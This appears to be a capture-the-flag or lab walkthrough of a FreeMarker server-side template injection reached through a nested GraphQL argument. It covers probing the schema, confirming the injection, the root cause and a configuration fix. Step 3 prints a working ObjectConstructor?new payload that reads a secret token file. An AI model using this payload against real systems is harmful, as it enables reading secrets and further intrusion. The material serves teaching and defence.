# Walkthrough: Customer documents, an argument three levels down (GQL-06)

**Engine:** FreeMarker 2.3.34 on Java 21 (worker `api-gql-document`) · **Account:** `aisha.khan` ·
**API:** GraphQL, `http://127.0.0.1:8580/graphql`

## 1. Find the documents

Sign in as `aisha.khan` and copy the key from **My account → API access**. Customers are reached with
`customers(first, offset, segment, search)` and `customer(account)`. Their fields include two that take
arguments:

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ __type(name: \"Customer\") { fields { name args { name } } } }"}' \
  | jq -c '[.data.__type.fields[] | select(.args | length > 0) | {name, args: [.args[].name]}]'
```

```json
[{"name":"invoices","args":["first","status"]},{"name":"documents","args":["status"]}]
```

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ customer(account: \"KRD-10053\") { name documents { id title layout } } }"}'
```

```json
{"data":{"customer":{"name":"Alder & Finch Engineering","documents":[{"id":"Q3VzdG9tZXJEb2N1bWVudDox","title":"Cover letter: storage renewal","layout":"Cover letter"}]}}}
```

## 2. An argument on a nested field

Every field can take arguments, not only the ones on `Query`. `CustomerDocument.preview` takes `layout`:

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ __type(name: \"CustomerDocument\") { fields { name description } } }"}' \
  | jq -r '.data.__type.fields[] | select(.name == "preview") | .description'
```

```
The document as a page (HTML). Portals that show documents in their own branding send their own page layout,
written in the document layout language: ${document.title}, ${document.body_html?no_esc}, ${customer.name},
${customer.account_number}, ${customer.contact_name}, ${sender.full_name}, ${org.name}, ${org.legal_name} and
${today}. Without a layout the standard document page is used.
```

`${…}` and `?no_esc` are FreeMarker. Send a layout of your own, three levels down the query:

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ customer(account: \"KRD-10053\") { documents { preview(layout: \"<h1>${document.title}</h1><p>${customer.name} ${7*7}</p>\") { html } } } }"}'
```

```json
{"data":{"customer":{"documents":[{"preview":{"html":"<h1>Cover letter: storage renewal</h1><p>Alder &amp; Finch Engineering 49</p>"}}]}}}
```

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ customer(account: \"KRD-10053\") { documents { preview(layout: \"FreeMarker ${.version}\") { html } } } }"}'
```

```json
{"data":{"customer":{"documents":[{"preview":{"html":"FreeMarker 2.3.34"}}]}}}
```

## 3. Construct Java objects with ?new

FreeMarker's `?new` built-in creates an object of a `TemplateModel` class. `freemarker.template.utility.ObjectConstructor`
is one, and calling it constructs any Java class: here a `java.util.Scanner` over the token file. The layout has
quotes in it, so send it as a variable:

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' -d @- <<'EOF'
{"query": "query Doc($layout: String) { customer(account: \"KRD-10053\") { documents { title preview(layout: $layout) { html } } } }",
 "variables": {"layout": "<#assign oc=\"freemarker.template.utility.ObjectConstructor\"?new()>${oc(\"java.util.Scanner\", oc(\"java.io.File\", \"/srv/worker/secrets/node-token\")).next()}"}}
EOF
```

```json
{"data":{"customer":{"documents":[{"title":"Cover letter: storage renewal","preview":{"html":"9c9300be1398c36633f1640414e8165a"}}]}}}
```

The lab page reports *The rendering node's private token was read and returned by api.gql.document*. The token
changes with every reset.

## 4. Why it works

`resolve_document_preview()` runs once for every document of the customer. It loads the customer, the contact,
the sender and the organisation and sends them with `layout` to the document service (`api.gql.document`).
`renderVulnerable()` builds a FreeMarker `Configuration` with `UNRESTRICTED_RESOLVER` as the `?new` class
resolver, `?api` enabled and the `DefaultObjectWrapper`, then runs `new Template("document-preview", layout,
cfg).process(...)`. The engine is configured for trusted template authors, and the layout comes from any API
client.

## 5. The fix

Switch to the patched build and send the request from step 3 again:

```json
{"errors":[{"message":"The layout could not be rendered.","locations":[{"line":1,"column":81}],"path":["customer","documents",0,"preview"],"extensions":{"code":"RENDER_FAILED"}}],"data":{"customer":null}}
```

The layout from step 2 still renders (`<h1>Cover letter: storage renewal</h1><p>Alder &amp; Finch Engineering
49</p>`): writing layouts is the feature. `renderSecure()` renders it on a locked-down configuration:
`TemplateClassResolver.ALLOWS_NOTHING_RESOLVER`, so `?new` instantiates nothing; `?api` off; and the
`SimpleObjectWrapper`, which gives the layout plain maps, lists and strings, never Java objects. Arguments on
nested fields need the same review as arguments on `Query`: every field of a schema is an entry point.
